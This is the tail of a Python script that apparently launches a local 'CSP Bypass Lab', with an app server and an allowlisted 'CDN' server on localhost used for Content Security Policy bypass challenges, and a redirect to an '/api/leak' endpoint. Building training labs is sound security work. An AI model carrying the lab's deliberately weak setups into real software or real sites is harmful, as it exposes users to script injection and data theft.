            self._redirect(APP_LOCAL + "/api/leak" + (("?" + raw_query) if raw_query else ""))
            return
        self._not_found()


def main():
    if len(sys.argv) > 1 and sys.argv[1] in ("-h", "--help"):
        print(__doc__)
        return
    try:
        app_server = ThreadingHTTPServer(("127.0.0.1", MAIN_PORT), BaseLabHandler)
    except OSError as exc:
        print(f"Could not bind 127.0.0.1:{MAIN_PORT}: {exc}\nIs another process using port {MAIN_PORT}?", file=sys.stderr)
        raise SystemExit(1)
    try:
        cdn_server = ThreadingHTTPServer(("127.0.0.1", CDN_PORT), CdnHandler)
    except OSError as exc:
        app_server.server_close()
        print(f"Could not bind 127.0.0.1:{CDN_PORT}: {exc}\nIs another process using port {CDN_PORT}?", file=sys.stderr)
        raise SystemExit(1)

    app_server.daemon_threads = True
    cdn_server.daemon_threads = True
    t = threading.Thread(target=cdn_server.serve_forever, daemon=True, name="cdn")
    t.start()

    print("CSP Bypass Lab is running")
    print(f"  App : http://localhost:{MAIN_PORT}")
    print(f"  CDN : http://localhost:{CDN_PORT}  (allowlisted third-party origin in some challenges)")
    print("  Open the app URL in your browser. Press Ctrl+C to stop.")
    try:
        app_server.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down...")
    finally:
        app_server.shutdown() if False else None
        app_server.server_close()
        cdn_server.shutdown()
        cdn_server.server_close()


if __name__ == "__main__":
    main()
